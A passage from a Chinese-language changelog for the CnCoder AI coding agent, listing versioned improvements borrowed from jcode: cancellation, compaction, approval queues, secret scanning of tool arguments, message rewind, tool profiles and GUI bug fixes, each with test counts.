**实现**：
- 新增 `decision_journal` 模块：结构化记录 agent 每步推理决策原因
- `DecisionType` 枚举覆盖所有决策类型（Final/Continue/ThinkOnly/Invalid 等 13 种）
- `DecisionEntry` 包含决策序号、类型、原因、迭代轮次、时间戳
- `record` / `record_with_context` 记录决策，支持附加上下文数据
- `get_entries` / `entry_count` 查询决策记录
- `stats_by_type` 按类型统计决策次数
- `summary_report` 生成人类可读的决策摘要
- 进程级内存缓冲，按 session_id 隔离，会话结束调用 `forget` 清理

**整合到 agent 主循环**：
- 步骤分类后调用 `record`，记录 StepClassification 对应的决策类型
- 包含触发条件（finish_reason、tool_calls 数量等）和人类可读描述
- 解决 StepClassification 仅运行时使用、无法事后回溯的问题

#### 改进#14: Tool Parallelism Budget（工具并行预算限制）[Medium]

**借鉴**：jcode `parallelism_budget`。

**实现**：
- 新增 `parallelism_budget` 模块：限制工具并行执行数量，防止资源耗尽
- 动态并行度调整，基于系统负载和工具成功率自适应
- `batch_tool_calls` 将工具调用列表分批，每批不超过当前并行度
- `record_success` / `record_failure` 记录工具执行结果，影响并行度调整
- `configure` 手动设置最大并行度
- `force_restore_max` 强制恢复最大并行度
- 滑动窗口采样工具成功率，连续失败时自动降低并行度

**注**：当前 agent 工具执行为串行模式，本模块作为基础设施预留，未来实现并行工具执行时启用。

#### 测试与质量

- 新增 42 个单元测试（tool_cooldown 10 + rate_limiter 10 + decision_journal 11 + parallelism_budget 11）
- 修复 `test_exponential_backoff` 断言失败：冷却到期时重置 `consecutive_failures`
- 修复 `summary_report` 死锁：持锁时直接计算 stats，避免调用 `stats_by_type` 再次获取同一把锁
- 全量测试 1101 passed / 2 failed（均为预存问题，非本次引入）
- `cargo check` 通过

## [0.1.99] - 2026-07-25

### 借鉴 jcode 改进：取消信号、软中断、心跳、压缩追踪、消费账本、会话指标等 10 项

继续深度借鉴 jcode 的优秀设计，实施回合级取消注册表、软中断注入、流式心跳、压缩事件追踪、配置重载监听器、Provider 消费账本、无锁会话指标、启动性能剖析、会话备份清理和超限压缩恢复。

#### 改进#1: Turn Cancel Registry（回合级取消信号注册表）[High]

**借鉴**：jcode `turn_cancel_registry`。

**实现**：
- 新增 `turn_cancel_registry` 模块：进程级全局注册表，维护 session_id → 活跃 turn 取消令牌映射
- `ActiveTurnGuard` RAII 结构体管理注册与清理，drop 时自动移除
- `register_active_turn(session_id, token)` 注册当前 turn 的取消令牌
- `cancel_session(session_id)` 即时取消所有活跃 turn，无需获取 agent 锁
- 解决 agent mutex 占用时取消信号无法及时传达的问题

#### 改进#2: Soft Interrupt System（软中断系统）[High]

**借鉴**：jcode `soft_interrupt`。

**实现**：
- 新增 `soft_interrupt` 模块：允许用户在 agent 执行期间发送消息
- `SoftInterrupt` 结构体带优先级（urgent）和来源标记
- 全局队列按 session_id 隔离，支持持久化
- `take_post_tool_soft_interrupt` 在工具执行后安全点注入用户消息
- `format_injected_message` 将多个中断合并为单条系统消息
- 集成到 `AgentLoop::run`：工具执行后检查紧急中断并注入

#### 改进#3: Stream Keepalive Events（流式心跳事件）[Medium]

**借鉴**：jcode `stream_keepalive_ticker`。

**实现**：
- 在 `collect_stream` 中启动独立心跳 task，每 15 秒发送 `StreamKeepalive` 事件
- 防止 SSE 代理/负载均衡器因空闲超时断开连接
- `cancellation_token` 触发时自动终止心跳 task
- 前端 `useAgent.ts` 静默忽略心跳事件（不显示，仅保持连接活跃）
- Tauri `lib.rs` 序列化 `StreamKeepalive` 事件

#### 改进#4: Compaction Event Tracking（压缩事件追踪）[Medium]

**借鉴**：jcode `compaction_event`。

**实现**：
- 新增 `compaction_event` 模块：结构化记录每次压缩的指标
- `CompactionEvent` 包含触发原因、token 变化、耗时、消息处理数量等
- `CompactionEventTracker` 支持历史记录（默认 50 条）和统计快照
- 集成到 `ContextManager`：压缩后记录事件，支持压缩效果分析

#### 改进#5: Config Reload Listeners（配置重载监听器）[Medium]

**借鉴**：jcode `notify_config_reloaded`。

**实现**：
- 新增 `config_reload_listeners` 模块：发布-订阅模式
- `on_config_reloaded(callback)` 注册配置重载回调
- `notify_config_reloaded()` 通知所有订阅者触发缓存失效等副作用
- panic 隔离：单个回调 panic 不影响其他回调
- 集成到 `config_watcher`：热重载后通知监听器（与 watch channel 互补）

#### 改进#6: Provider Activity Ledger（Provider 消费账本）[Medium]

**借鉴**：jcode `provider_activity_ledger`。

**实现**：
- 新增 `provider_activity` 模块（cncoder-models）：跨 provider 消费统计
- `ProviderSpend` 按日/月/全部三档统计 USD 消费
- `record_spend(source_key, usd)` 记录消费，自动滚动日期桶
- 磁盘持久化到 `provider-activity.json`，进程重启后恢复
- 跨会话、跨进程共享，支持用户查看累计使用成本

#### 改进#7: Lock-free Session Metrics（无锁会话指标）[Medium]

**借鉴**：jcode `session_metrics`。

**实现**：
- 新增 `session_metrics` 模块：会话指标存储在进程级全局注册表
- 滑动窗口（20 个样本）计算近期 token 使用率
- `record_token_usage`/`record_turn`/`record_activity` 记录指标
- `snapshot` 获取快照，`forget` 清理会话指标防止内存泄漏
- `forget_inactive` 清理不活跃会话指标
- 外部系统（如调度器、dashboard）可无锁读取会话指标

#### 改进#8: Startup Profile（启动性能剖析）[Low]

**借鉴**：jcode `startup_profile`。

**实现**：
- 新增 `startup_profile` 模块：启动过程关键节点打标记
- `init()` 记录启动开始时间，`mark(name)` 打阶段标记
- `report()` 生成格式化报告（含 delta 和 from_start）
- `report_to_log()` 输出报告到日志
- 用于回归检测和性能优化定位

#### 改进#9: Session Backup Pruning（会话备份清理）[Low]

**借鉴**：jcode `session/maintenance`。

**实现**：
- 新增 `session_backup_pruning` 模块：定期清理过期 .bak 文件
- 速率限制：每小时最多执行一次清理
- 保留 7 天内的备份文件，超期自动删除
- `force_prune` 跳过速率限制，用于手动触发
- 仅清理 .bak 文件，不影响原始会话文件

#### 改进#10: Oversized OpenAI Compaction Recovery（超限压缩恢复）[High]

**借鉴**：jcode `oversized_compaction`。

**实现**：
- 新增 `oversized_compaction` 模块：从 OpenAI `context_length_exceeded` 错误消息中解析实际 token 数和限制数
- `parse_oversized_error(err_str)` 提取 max_tokens、actual_tokens、溢出比例
- 根据溢出比例计算建议保留消息数（轻微超限保留 4 条，中度 3 条，严重 2 条）
- `diagnostic_message` 生成诊断信息，发送 `Warning` 事件给前端
- 集成到 `AgentLoop` 错误处理：超限时解析并记录诊断，再触发压缩重试
- 流式 usage 实时更新：`collect_stream` 中收到 usage 立即更新 `session_metrics`，即使推理中断也能记录已消费 token

#### 测试与验证

- 新增 28 个单元测试（oversized_compaction 12、session_metrics 6、startup_profile 5、session_backup_pruning 5）
- `cargo check` 通过（仅 1 个无关 dead_code 警告）
- 完整测试套件：1060 passed / 1 failed（预先存在的 error.rs 测试失败，与本次改动无关）
- 版本号统一更新至 0.1.99（9 个 Cargo.toml + package.json + tauri.conf.json）

## [0.1.98] - 2026-07-25

### 借鉴 jcode 改进：崩溃检测、审批队列、工具入参密钥检测、缓存归因联动

继续深度借鉴 jcode 的优秀设计，实施 PID 崩溃检测、审批队列持久化、工具入参层密钥检测和缓存违背归因联动。

#### 改进#1: PID-based 崩溃检测 [High]

**借鉴**：jcode `restart_snapshot` 的 `pid_alive` 集成。

**实现**：
- 为 `RestartSnapshot` 添加 `pid: u32` 字段，`save_current_snapshot` 时记录当前进程 PID
- 新增 `is_pid_alive(pid)` 跨平台函数（Unix: libc::kill(pid, 0)；Windows: OpenProcess）
- 新增 `is_crash_recovery()` 函数：检查快照中的 PID 是否已退出，判定是否为崩溃恢复
- 更新 `get_restorable_session()`：若快照 PID 仍存活（多实例启动），跳过自动恢复
- `#[serde(default)]` 兼容旧格式快照（无 pid 字段）
- 测试：新增 10 个单元测试覆盖 PID 存活检测、崩溃判定、向后兼容等场景

#### 改进#2: PermissionResult::Queued + 审批队列持久化 [High]

**借鉴**：jcode `safety::ApprovalQueue` 和 `PermissionResult::Queued`。

**实现**：
- 为 `PermissionResult` 添加 `Queued { request_id }` 变体，支持异步非阻塞审批
- 新增 `ApprovalQueue` 模块（`cncoder-sandbox/src/approval_queue.rs`）：
  - `enqueue`/`resolve`/`check` 完整的入队、解决、查询流程
  - TTL 过期清理：超过默认 300 秒的未决请求自动转为 Timeout
  - 磁盘持久化：原子写入 `approval-queue.json`，进程崩溃后可恢复
  - 加载时自动过滤已过期请求（直接标记 Timeout）
  - 全局单例（OnceLock）+ 便捷函数（enqueue/resolve/check/cleanup_expired）
- `PermissionResult` 新增 `is_pending()` 和 `queued_request_id()` 方法
- `SandboxGuard` 的 match 补齐 `Queued` 分支处理
- 测试：新增 14 个单元测试覆盖入队、解决、过期清理、持久化、全局队列等场景

#### 改进#3: 工具入参层密钥检测 [High]

**借鉴**：jcode `scan_tool_input` 的工具入参密钥扫描。

**实现**：
- 新增 `scan_tool_arguments(tool_name, args)` 函数：将工具参数 JSON 序列化后扫描密钥
- 新增 `should_block_for_secrets(findings)` 函数：Critical 级别（私钥、AWS Secret Key）阻断执行
- 新增 `format_tool_args_warning(findings)` 函数：High/Medium 级别生成非阻断警告
- 集成到 `AgentLoop` 工具预检查路径（agent.rs:7498）：权限检查通过后、实际执行前扫描
  - Critical：阻断，加入 `permission_denied_tools`
  - High/Medium/Low：记录警告日志，允许执行
- 与 post_edit 扫描互补：post_edit 扫描已写入文件，工具入参扫描在执行前拦截
- 测试：新增 10 个单元测试覆盖 AWS Key、GitHub Token、私钥、正常参数、分级阻断等场景

#### 改进#4: DocumentedInvalidation + cache miss 检测器联动 [Medium]

**借鉴**：jcode `cache_tracker` 与 `cache_invalidation` 的归因联动。

**实现**：
- 新增 `attribute_violation_with_time_window(violation_reason, since)` 函数：按时间窗口过滤失效记录
- 重构 `record_global_request` 集成归因逻辑：
  1. 检测到前缀哈希违背时，查询自上次请求以来的 `CacheInvalidationRecord`
  2. 调用 `attribute_violation_with_time_window` 进行归因
  3. 在日志中同时输出原始违背原因和归因结果
- 新增 `LAST_REQUEST_TIME` 全局变量跟踪上次请求时间
- 默认归因窗口 3600 秒（无上次请求时间时回退使用）
- 测试：新增 4 个单元测试覆盖时间窗口过滤、归因集成、请求时间更新等场景

#### 测试统计

- cncoder-sandbox: 74 个测试通过（+14 新增）
- cncoder-core cache_tracker: 17 个测试通过（+4 新增）
- cncoder-core restart_snapshot: 17 个测试通过（+10 新增）
- cncoder-core secrets_scan: 24 个测试通过（+10 新增）
- 总计新增 38 个单元测试，全部通过

## [0.1.97] - 2026-07-24

### 借鉴 jcode 改进：权限审批流程与消息级 Rewind

继续借鉴 jcode 的优秀设计，实施权限审计日志集成、Action 分级验证和消息级 Rewind 功能。

#### 改进#1: ActionLog 权限审计日志集成 [High]

**借鉴**：jcode `safety::SafetySystem` 的 `ActionLog.tier` 字段和审批流程关联设计。

**实现**：
- 为 `AuditEntry` 添加 `action_tier: Option<ActionTier>` 和 `permission_request_id: Option<String>` 字段，记录动作分级和关联审批请求 ID
- 新增 `AuditLogger::create_entry_with_tier` 方法，支持填充新字段（原 `create_entry` 保持向后兼容）
- 重写 `SandboxGuard::guard_operation` 集成完整的审批流程：
  1. 先进行硬性安全检查（危险命令、黑名单、路径越界等），拒绝直接终止
  2. 硬性检查通过后调用 `classify_action` 推导 `ActionTier`
  3. `AutoAllowed`：自动放行，审计 tier=AutoAllowed
  4. `RequiresPermission` 且已注入 notifier：构造 `PermissionRequest` 请求用户审批，审计 tier=RequiresPermission 并关联 request_id
  5. `RequiresPermission` 但未注入 notifier：回退到 `check_operation` 结果（保持向后兼容）
- 为 `PermissionManager` 添加 `has_notifier()` 方法，用于判断是否走审批流程

**测试**：新增 7 个单元测试覆盖 AutoAllowed 路径、硬性拒绝路径、notifier 注入后审批通过/拒绝/超时、未注入 notifier 回退、request_id 一致性验证。cncoder-sandbox 全部 60 个测试通过。

#### 改进#2: Action 分级与 AutoAllowed 白名单验证 [Medium]

**借鉴**：jcode `safety::ActionTier` 的两级分类设计（AutoAllowed / RequiresPermission，无 "always denied"）。

**验证结果**：
- 本项目已有 `ActionTier` 枚举和 `classify_action` 方法，基于 `RiskLevel` 和持久化规则推导
- 与 jcode 的差异：jcode 基于工具名白名单（read/glob/grep 等 11 个只读工具），本项目基于 `RiskLevel`（Low → AutoAllowed）
- 本项目在 `SandboxGuard::guard_operation` 中实际调用 `classify_action` 做拦截（比 jcode 更严格，jcode 的 `classify` 仅用于日志分组，不在生产路径自动调用）
- GUI 和 server 均已调用 `guard_operation` 记录审计日志
- 实现完整，无需额外修改

#### 改进#3: 消息级 Rewind + Undo 快照 [Medium]

**借鉴**：jcode Tier 1 Message Rewind（`rewind_to_message` / `undo_rewind` / `RewindUndoSnapshot`）。

**实现**：新增 `crates/cncoder-core/src/message_rewind.rs` 模块，提供对话消息级别的回滚能力：
- `MessageRewindSnapshot`：保存回滚前的完整消息列表，用于一步 undo
- `compute_rewind_targets`：计算可回滚的消息索引列表（只对 user/assistant 消息编号，1-based）
- `rewind_to_message`：执行消息级 Rewind，返回截断后的消息列表和结果
- `list_rewind_points`：列出可回滚的消息点（用于 UI 显示）
- **配对安全**：截断时若目标消息是带 `tool_calls` 的 assistant 消息，自动回退到前一条可回滚消息，避免留下未配对的 tool_calls（API 400 错误）
- **一步 undo**：仅保留最近一次 rewind 前的快照（`Option` 包装）

在 `Session` 中集成：
- 新增 `rewind_undo_snapshot: Option<MessageRewindSnapshot>` 字段（纯内存，不序列化）
- 新增 `rewind_to_message(index)` / `undo_rewind()` / `has_rewind_undo()` / `list_rewind_points()` / `rewind_target_count()` 方法
- 修改 messages 后自动同步到 `AgentLoop` 和 `ContextManager`（通过 `set_messages`）

**测试**：12 个单元测试覆盖目标过滤、基本回滚、首条消息回滚、索引越界、tool_calls 配对安全、首条带 tool_calls、回滚点列表、预览截断、空消息列表、快照构造、消息完整性验证。

#### 测试统计

- cncoder-sandbox: 60 passed（含 7 个新增）
- cncoder-core message_rewind: 12 passed
- 全项目 `cargo check --workspace` 编译通过

## [0.1.96] - 2026-07-24

### 借鉴 jcode 改进：工具系统与错误恢复增强

全面参考 jcode 项目的优秀设计，实施三项重要改进，提升工具管理灵活性和错误恢复韧性。

#### 改进#1: 工具 Profile 系统 [High]

**借鉴**：jcode `ToolConfig` 的 `base_allowed_tools` / `enabled` / `disabled` 设计。

**实现**：在 `AgentLoopConfig` 中添加三层工具控制机制：
- `tool_profile`：预设工具集（"full" 不限制 / "minimal" 核心读写 / "none" 无内置工具）
- `enabled_tools`：显式启用列表，支持 "*" 通配符，优先级高于 profile
- `disabled_tools`：显式禁用列表，从允许集中移除

新增方法：
- `tool_profile_set()`：根据 profile 返回基础工具集
- `resolve_allowed_tools()`：结合 profile + enabled + disabled 解析最终允许集
- `is_tool_profile_allowed()`：检查单个工具是否被 profile 系统允许

与 `AgentMode` 的工具白名单叠加使用：profile 控制基础工具集，AgentMode 在此基础上进一步收窄。

**测试**：16 个单元测试覆盖默认值、full/minimal/none profile、别名（lite/off/disabled）、大小写不敏感、通配符、显式列表、禁用覆盖、组合场景、规范化、空值忽略等。

**文件**：`crates/cncoder-core/src/agent.rs`

#### 改进#2: 上下文超限重试预算 [High]

**借鉴**：jcode `turn_loops.rs` 的 `MAX_CONTEXT_LIMIT_RETRIES` 和 `try_auto_compact_after_context_limit` 机制。

**实现**：当 provider 返回上下文超限错误时，自动触发压缩并重试推理，而非直接失败：
- 新增 `MAX_CONTEXT_LIMIT_RETRIES = 5` 常量（与 jcode 一致）
- 新增 `context_limit_retries` 字段到 `AgentLoopState`（持久化，会话恢复后保留）
- 新增 `is_context_limit_error()` 方法，识别各种 provider 的超限错误：
  - OpenAI: "maximum context length", "context_length_exceeded"
  - Anthropic: "context window", "too long"
  - 通义千问/文心一言: "上下文长度", "token 超限"
  - 通用: "request too large", "too many tokens", "reduce the length"
- 推理失败时检测超限错误，递增计数器，转入 Compacting 状态压缩后重试
- 推理成功时重置计数器
- `attempt_task_retry` 中同步重置此计数器

**测试**：5 个单元测试覆盖错误识别（中英文、大小写不敏感）、误判防护、字段初始化、常量值范围。

**文件**：`crates/cncoder-core/src/agent.rs`

#### 改进#3: StdinInputRequest 交互式工具协议 [High]

**借鉴**：jcode `StdinInputRequest` 和 `ToolContext.stdin_request_tx` 的四元组协议设计。

**实现**：为工具系统添加交互式 stdin 输入能力，使工具（如 bash）能在子进程需要输入时向前端请求：
- 新增 `StdinInputRequest` 结构体：
  - `request_id`：唯一标识，用于匹配请求与响应
  - `prompt`：提示文本（如 "Password: "），前端可展示
  - `is_password`：true 时前端用密码框遮蔽输入
  - `response_tx`：oneshot channel sender，工具端持有 receiver 阻塞等待
- `ToolContext` 新增 `stdin_request_tx` 字段（`Option<UnboundedSender<StdinInputRequest>>`）
- `Option` 表示 headless/无前端场景下为 `None`，工具应降级处理
- 使用 `UnboundedSender` 避免工具执行阻塞在 channel 满时

**数据流**：工具检测子进程需要 stdin → 通过 mpsc channel 发送 StdinInputRequest → 服务器转发到前端 → 用户输入 → oneshot channel 回传 → 工具写入子进程 stdin。

**测试**：5 个单元测试覆盖默认无通道、oneshot 通信、mpsc 转发、channel 关闭错误处理、可设置通道。

**文件**：`crates/cncoder-tools/src/types.rs`、`crates/cncoder-tools/src/mcp_server.rs`、`crates/cncoder-server/src/main.rs`、`crates/cncoder-cli/src/{main,headless,provider_factory}.rs`、`gui/src-tauri/src/lib.rs`、`crates/cncoder-tools/src/{executor,hashline,patch}.rs`

### 借鉴 jcode 改进：网络韧性与上下文压缩优化（批次二）

继续参考 jcode 项目，实施七项中低难度改进，提升网络韧性、上下文压缩安全性和开发体验。

#### 改进#4: 网络重试抖动退避 [Medium]

**借鉴**：jcode `retry_backoff_delay` 的 0.8-1.2 倍随机抖动。

**实现**：在 `wait_until_probably_online` 的指数退避中加入 `jitter_duration`，使用纳秒时间戳作为随机源（避免引入 rand 依赖），防止多个客户端在网络恢复时同时重连造成"惊群"效应。

**测试**：覆盖于现有 network_retry 测试集。

**文件**：`crates/cncoder-models/src/network_retry.rs`

#### 改进#5: 紧急工具输出截断（head+tail 保留）[Medium]

**借鉴**：jcode `emergency_truncate_tool_results`。

**实现**：新增 `emergency_truncate_tool_result` 和 `emergency_truncate_tool_results`，与原有 `truncate_str`（仅保留头部）不同，保留 head（max_chars/2）+ tail（max_chars/4），中间用省略号标记。工具输出的开头通常含状态信息，结尾含最终结果，两者都重要。

**测试**：2 个单元测试覆盖 head+tail 保留和批量截断。

**文件**：`crates/cncoder-core/src/context.rs`

#### 改进#6: safe_compaction_cutoff 安全压缩截止点 [High]

**借鉴**：jcode `safe_compaction_cutoff`。

**实现**：替换 `compact()` 中原有的简单边界调整逻辑。新函数扫描保留段中所有 tool_result 的 tool_call_id，若其配对的 tool_use 落在丢弃段，则向前回溯扩大保留段，直到每条 tool_result 都有配对的 tool_use。处理一般情形：保留段中可能有多个交错 tool_call/tool_result 对。无法完全配对时返回 0（放弃压缩），避免 API 400 错误。

**测试**：4 个单元测试覆盖配对回退、无 tool 消息、已配对不变、多交错场景。

**文件**：`crates/cncoder-core/src/context.rs`

#### 改进#7: Levenshtein 工具名纠错 [Medium]

**借鉴**：jcode `levenshtein` 和 "did you mean" 建议逻辑。

**实现**：新增 `levenshtein`（双行 DP）、`suggest_tool_names`（子串优先 + 距离阈值缩放）、`format_tool_suggestion`。两处 `ToolNotFound` 错误（executor 风险检查前和执行前）均附加"（你是否想调用: xxx？）"提示，帮助模型自我纠正拼写错误。

**测试**：6 个单元测试覆盖距离计算、近似匹配、无匹配、子串优先、提示格式。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### 改进#8: opt-level 开发构建调优 [Low]

**借鉴**：jcode `[profile.dev.package."*"]` 配置。

**实现**：在根 `Cargo.toml` 添加 `[profile.dev.package."*"] opt-level = 1`，依赖包（reqwest/serde/tokio 等，很少重编译）在 dev 下也做基础优化，显著加速运行时，同时不影响自身代码的增量编译速度（自身仍 opt-level = 0）。

**文件**：`Cargo.toml`

#### 改进#9: 共享 HTTP 客户端（连通性探测）[Low]

**借鉴**：jcode 共享 reqwest::Client 思路。

**实现**：`probe_connectivity` 改用 `shared_probe_client()`（`OnceLock<reqwest::Client>` 懒初始化），进程内复用同一 client，避免在 `wait_until_probably_online` 的重试循环中每次都构造新 client（含连接池、TLS 会话），减少开销并复用连接。

**测试**：覆盖于现有 network_retry 测试集。

**文件**：`crates/cncoder-models/src/network_retry.rs`

#### 改进#10: 请求 payload 过大错误识别 [Medium]

**借鉴**：jcode `is_request_payload_too_large_error`。

**实现**：新增函数识别 HTTP 413、"request entity too large"、"payload too large"、"payload_too_large"、"request too large" 等模式，用于在 provider 调用失败时区分 payload 过大（需压缩）与其他错误。

**测试**：1 个单元测试覆盖正负样本。

**文件**：`crates/cncoder-core/src/context.rs`

### 测试验证

- cncoder-core：883 个测试全部通过（含 7 个新增）
- cncoder-tools：403 个测试全部通过（含 6 个新增）
- cncoder-models：5 个 network_retry 测试全部通过
- 工作区全量编译通过

## [0.1.95] - 2026-07-24

### 功能测试与 Bug 修复（R17）

通过实际安装运行 CnCoder GUI 与 CLI，模拟用户操作测试 skill 搜索、安装、卸载等核心功能，发现并修复以下问题。同时借鉴 jcode 项目优点改进 skill 系统。

#### Bug#1: GUI 默认市场名不一致 [High]

**修复**：GUI `parse_market_ref` 函数默认市场名错误使用 `cncoder_official`（下划线），而 CLI 和默认市场源使用 `cncoder-official`（连字符），导致 GUI 市场安装时无法找到默认市场。已统一为连字符格式。

**文件**：`gui/src-tauri/src/lib.rs`

#### Bug#2: 市场清单拉取错误提示不友好 [High]

**修复**：市场清单拉取失败时无法区分网络超时、连接被屏蔽和仓库不存在（404），用户难以排查。现在：
- 超时（30s）时提示检查网络连接或代理设置
- 连接失败时提示 raw.githubusercontent.com 可能被屏蔽
- 404 时明确指出仓库路径和分支下未找到 marketplace.json
- 主清单 404 时自动尝试备用路径并记录日志

**文件**：`crates/cncoder-plugins/src/marketplace.rs`

#### Bug#3: DiffViewer CompareFilesMode 缺失 isMountedRef [High]

**修复**：文件对比模式异步调用 `compare_files` 后直接 setState，若用户在对比过程中切换 Diff 模式会触发"setState on unmounted component"警告。已添加 isMountedRef 守卫。

**文件**：`gui/src/components/DiffViewer.tsx`

#### Bug#4: ChatPanel 会话关闭内存泄漏 [Medium]

**修复**：关闭会话时只过滤 `sessions` state，但 `sessionEventsRef`（Map）和 `inputDraftsRef`（Map）中该会话的 entry 未被删除，长时间使用下反复打开/关闭会话会造成内存持续增长。已补充 Map.delete 清理。

**文件**：`gui/src/components/ChatPanel.tsx`

#### Bug#5: 新建会话未重置 toolCallDecisions [Medium]

**修复**：`handleNewSession` 重置了 `processedEventCountRef`、`runningSessionIdRef`、`toolCallIndexRef`，但遗漏了 `setToolCallDecisions(new Map())`，导致状态语义不一致。已补充。

**文件**：`gui/src/components/ChatPanel.tsx`

#### Bug#6: DiffViewer handleToggleCompare setState updater 反模式 [Medium]

**修复**：在 `setCompareMode` 的 updater 函数中调用其他 setState（`setSelectedCheckpoint`、`setCompareFrom`、`setDiff`），React 反模式，StrictMode 下双调用会导致问题。已改为 useEffect 监听 compareMode 变化做清理。

**文件**：`gui/src/components/DiffViewer.tsx`

#### Bug#7: StatusBar 缺失 isMountedRef 与下拉框无外部关闭 [Medium]

**修复**：
- 初始化加载 AgentMode/EffortLevel 和 mode_history 的 `.then` 回调缺少 isMountedRef 检查
- mode_history 请求缺少 seq 保护，快速打开/关闭选择器时旧请求会覆盖新结果
- 两个下拉框（模式选择器、努力级别选择器）没有"点击外部关闭"机制
- `handleToggleMode` 失败回滚使用闭包 `mode` 而非函数式更新
- `data-tooltip-long` 属性逻辑错误（空字符串不触发 long 模式）

**文件**：`gui/src/components/StatusBar.tsx`

#### Bug#8: PluginManager handleInstallFromMarket 卸载后 setState [Medium]

**修复**：市场技能安装的 `await installFromMarketplace(...)` 后调用 `showFeedback` 和 `setInstallingSkill` 缺少 isMountedRef 检查。已补充。

**文件**：`gui/src/components/PluginManager.tsx`

#### Bug#9: Skill 搜索失败 fallback 不合理 [Low]

**修复**：`search_skills` 失败时 `setSkillResults([])` 会导致显示"未找到匹配的 Skill"而非全部插件。已改为 `setSkillResults(null)` 回退到显示全部。

**文件**：`gui/src/components/PluginManager.tsx`

#### Bug#10: ToolBrowserTab JSON.parse 错误提示不友好 [Medium]

**修复**：工具执行时 JSON.parse 失败会被外层 catch 捕获，显示"执行失败: SyntaxError: Unexpected token..."，用户难以定位是 JSON 格式问题。已单独 try/catch JSON.parse 并给出"参数 JSON 格式无效"明确提示。

**文件**：`gui/src/components/Settings.tsx`

#### 借鉴 jcode: Skill list 强制排序 [Improvement]

**改进**：借鉴 jcode 项目，`list_skill_metadata` 返回的列表强制按名称排序，避免 HashMap 迭代顺序随机导致系统提示字节变化，破坏 provider 端的 KV prompt cache。

**文件**：`crates/cncoder-plugins/src/runtime.rs`

### 额外清理

- 清理 target/debug 目录释放 185GB 磁盘空间（详见 v0.1.94 清理记录）

## [0.1.94] - 2026-07-24

### 第十五轮后端命令前端利用审计与修复（R15）

聚焦解决"后端定义但前端未调用"的 17 个命令，检查其功能定义完整性并在前端充分利用。本轮实现了以下前端功能对接：

#### R15-F1: 消息队列指示器（ChatPanel）

**新增**：利用 `get_pending_messages` 和 `clear_pending_messages` 命令，在 ChatPanel 输入区显示推理期间的排队消息计数及清空按钮。监听 `message-queued` 和 `process-queued-message` 事件实时更新。

**文件**：`gui/src/components/ChatPanel.tsx`

#### R15-F2: 会话消息刷新（ChatPanel）

**新增**：利用 `get_messages` 命令实现手动刷新会话消息功能。当前端显示与后端不同步时（如外部修改），用户可点击刷新按钮从后端重新拉取消息。

**文件**：`gui/src/components/ChatPanel.tsx`

#### R15-F3: AgentMode 历史记录（StatusBar）

**新增**：利用 `mode_history` 命令在模式选择器中显示最近 5 次模式切换历史，包括切换时间、源模式、目标模式和切换原因。

**文件**：`gui/src/components/StatusBar.tsx`

#### R15-F4: 检查点对比（DiffViewer）

**新增**：利用 `diff_checkpoints` 命令实现两个检查点之间的文件差异对比。用户可选择任意两个检查点进行对比，查看变更文件列表和具体 diff。

**文件**：`gui/src/components/DiffViewer.tsx`

#### R15-F5: Git 全量 diff（DiffViewer）

**新增**：利用 `git_diff_all` 命令获取所有变更文件的完整 diff，一键查看工作区全部改动。

**文件**：`gui/src/components/DiffViewer.tsx`

#### R15-F6: 工具浏览器（Settings）

**新增**：利用 `list_tools` 和 `execute_tool` 命令在设置面板新增"工具浏览器"标签页。支持查看所有已注册工具列表、工具参数定义，并可手动执行工具查看结果。

**清理**：移除冗余的 `get_tool_definitions` 后端命令（功能不完整，risk_level/category/permission_policy 返回空字符串，且与 `list_tools` 完全冗余）。前端工具浏览器统一使用 `list_tools`。

**文件**：`gui/src/components/Settings.tsx`、`gui/src-tauri/src/lib.rs`

#### R15-F7: Skill 搜索（PluginManager）

**新增**：利用 `search_skills` 命令在插件管理器的已安装视图添加 Skill 搜索框。支持按名称、触发词、标签、描述四级匹配（后端带 5 分钟缓存），300ms 防抖，请求序列号防止旧结果覆盖。搜索时忽略分类过滤，从全量插件中筛选匹配项。

**文件**：`gui/src/components/PluginManager.tsx`

#### 其他后端改进

- **AgentMode 工具白名单**：实现 Build/Plan/Compose/Review/Debug 五种模式下的工具调用限制
- **文心一言流式输出**：实现 `WenxinSseStream` 解析器处理文心一言特有的 SSE 格式
- **内存存储 panic 改造**：将 `PersistentMemoryStore::open_in_memory()` 从 panic 改为返回 `CoreResult<Self>`
- **EffortLevel 扩展思考**：支持 Low/Medium/High/XHigh 四级思考级别

## [0.1.93] - 2026-07-23

### 第十四轮功能完成性审计与修复（R14）

通过六维度并行审计（cncoder-core / cncoder-tools+codegraph / plugins+sandbox+models / server+cli / GUI 前端 / 前后端 API 契约），总计发现 59 项问题（6 High / 29 Medium / 24 Low）。前后端 API 契约一致性良好（0 高危，前端所有 invoke 调用均有后端注册）。本轮聚焦修复 12 项 High/Medium 缺陷，覆盖 TUI panic 后状态死锁、工具调用 ID 冲突、Terminal 多标签半实现、edit_transaction unwrap 竞态、Windows Job Object 静默失效、unreachable! panic 风险、provider None 时用户消息丢失等。

#### R14-F1: TUI panic 后重置 is_generating

**问题**：`tui.rs` 的 `send_message` 检测到上一个推理任务已结束（可能 panic）时，未重置 `is_generating` 状态，导致 TUI 死锁无法发送新消息。

**修复**：任务已结束且 `is_generating` 仍为 true 时，强制重置状态为 Idle 并提示用户。

**文件**：`crates/cncoder-cli/src/tui.rs`

#### R14-F2: TUI 工具调用 ID 唯一化

**问题**：`tui.rs` 的 `StreamDone` 事件处理使用 `format!("call_{}", tc.name)` 生成工具调用 ID，同一工具被多次调用时 ID 重复，导致 tool_result 无法正确配对。

**修复**：改用 `format!("call_{}_{}", idx, tc.name)` 包含索引，保证唯一性。

**文件**：`crates/cncoder-cli/src/tui.rs`

#### R14-F3: Terminal 移除多标签 UI

**问题**：`Terminal.tsx` UI 暴露多标签功能（addTab/closeTab/标签切换栏），但所有标签共享同一个 `useTerminal()` 实例，切换标签时输出/历史/运行状态不会隔离，造成用户困惑。

**修复**：移除多标签 UI，简化为单标签，消除用户困惑。

**文件**：`gui/src/components/Terminal.tsx`

#### R14-F4: edit_transaction unwrap 改为 ok_or_else

**问题**：`edit_transaction.rs:242` 的 `rollback` 中 `unwrap()` 与前面的 `if let Some` 逻辑矛盾，并发删除事务后可能 panic。

**修复**：改为 `ok_or_else` 返回错误。

**文件**：`crates/cncoder-core/src/edit_transaction.rs`

#### R14-F5: Windows Job Object 失败增加 warn 日志

**问题**：`os_sandbox.rs` 的 `AssignProcessToJobObject` 失败被静默忽略，沙箱资源限制可能静默失效，用户以为命令在沙箱内运行实际无限制。

